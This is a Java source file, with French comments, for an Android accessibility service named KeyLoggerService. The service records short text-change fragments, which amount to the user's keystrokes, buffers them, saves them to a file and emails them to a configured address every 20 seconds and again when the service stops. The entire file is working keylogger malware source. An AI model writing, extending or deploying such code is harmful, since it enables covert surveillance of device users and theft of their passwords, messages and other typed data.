package com.klsservices.keylogger;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.content.SharedPreferences;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class KeyLoggerService extends AccessibilityService {

    private static final String TAG = "KLSService";
    private StringBuilder keyBuffer = new StringBuilder();
    private EmailSender emailSender;
    private SharedPreferences prefs;
    private long lastSendTime = 0;
    private static final long SEND_INTERVAL = 20 * 1000; // TEST: 20 secondes

    // Interrupteur global : false = ne loggue plus rien
    public static volatile boolean loggingEnabled = true;
    private static volatile KeyLoggerService instance = null;

    public static KeyLoggerService getInstance() {
        return instance;
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        Log.d(TAG, "KeyLogger Service Connected");

        prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        emailSender = new EmailSender(this);

        // Diagnostic : verifier que les reglages email sont presents
        String from = prefs.getString("email_from", "");
        String to = prefs.getString("email_to", "");
        String pwd = prefs.getString("email_password", "");
        Log.d(TAG, "Settings check: from=" + (from.isEmpty() ? "<VIDE>" : from)
                + " to=" + (to.isEmpty() ? "<VIDE>" : to)
                + " password=" + (pwd.isEmpty() ? "<VIDE>" : "configure"));

        // Configure accessibility
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.DEFAULT;
        setServiceInfo(info);

        // Check if we need to send on start
        checkAndSendEmail();
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        // Logging desactive : on ignore tous les evenements
        if (!loggingEnabled) {
            Log.d(TAG, "Event ignore (loggingEnabled=false)");
            return;
        }

        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence text = event.getText() != null && !event.getText().isEmpty()
                    ? event.getText().get(0)
                    : null;

            if (text != null && text.length() > 0) {
                String charStr = text.toString();
                Log.d(TAG, "Evenement recu: fragment='" + charStr + "' len=" + charStr.length());

                // Filter out long text blocks (clipboard paste, autofill, etc.)
                if (charStr.length() <= 2) {
                    keyBuffer.append(charStr);

                    // Send email periodically
                    checkAndSendEmail();
                } else {
                    Log.d(TAG, "Fragment ignore (trop long, > 2 chars)");
                }
            }
        }
    }

    private void checkAndSendEmail() {
        long now = System.currentTimeMillis();

        if (keyBuffer.length() == 0) {
            Log.d(TAG, "checkAndSendEmail: buffer vide, rien a envoyer");
            return;
        }

        boolean shouldSend = false;

        if (lastSendTime == 0) {
            // First time
            shouldSend = true;
        } else if (now - lastSendTime >= SEND_INTERVAL) {
            // Time to send
            shouldSend = true;
        }

        if (shouldSend) {
            sendKeyLog();
        } else {
            Log.d(TAG, "checkAndSendEmail: attente, prochaine verification possible dans "
                    + (SEND_INTERVAL - (now - lastSendTime)) / 1000 + "s");
        }
    }

    /** Flush le buffer vers fichier + email (utilisé par le bouton pause et onDestroy). */
    public void flushAndSend() {
        sendKeyLog();
    }

    private void sendKeyLog() {
        if (keyBuffer.length() == 0) return;

        String log = keyBuffer.toString();
        keyBuffer = new StringBuilder();
        lastSendTime = System.currentTimeMillis();

        // Save to file
        LogWriter.saveLog(this, log);

        // Send by email
        emailSender.sendEmail(log);

        Log.d(TAG, "Log sent: " + log.length() + " chars");
    }

    @Override
    public void onInterrupt() {
        Log.d(TAG, "KeyLogger Service Interrupted");
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        // Flush remaining buffer before destroying
        if (keyBuffer.length() > 0) {
            sendKeyLog();
        }
        instance = null;
        Log.d(TAG, "KeyLogger Service Destroyed");
    }
}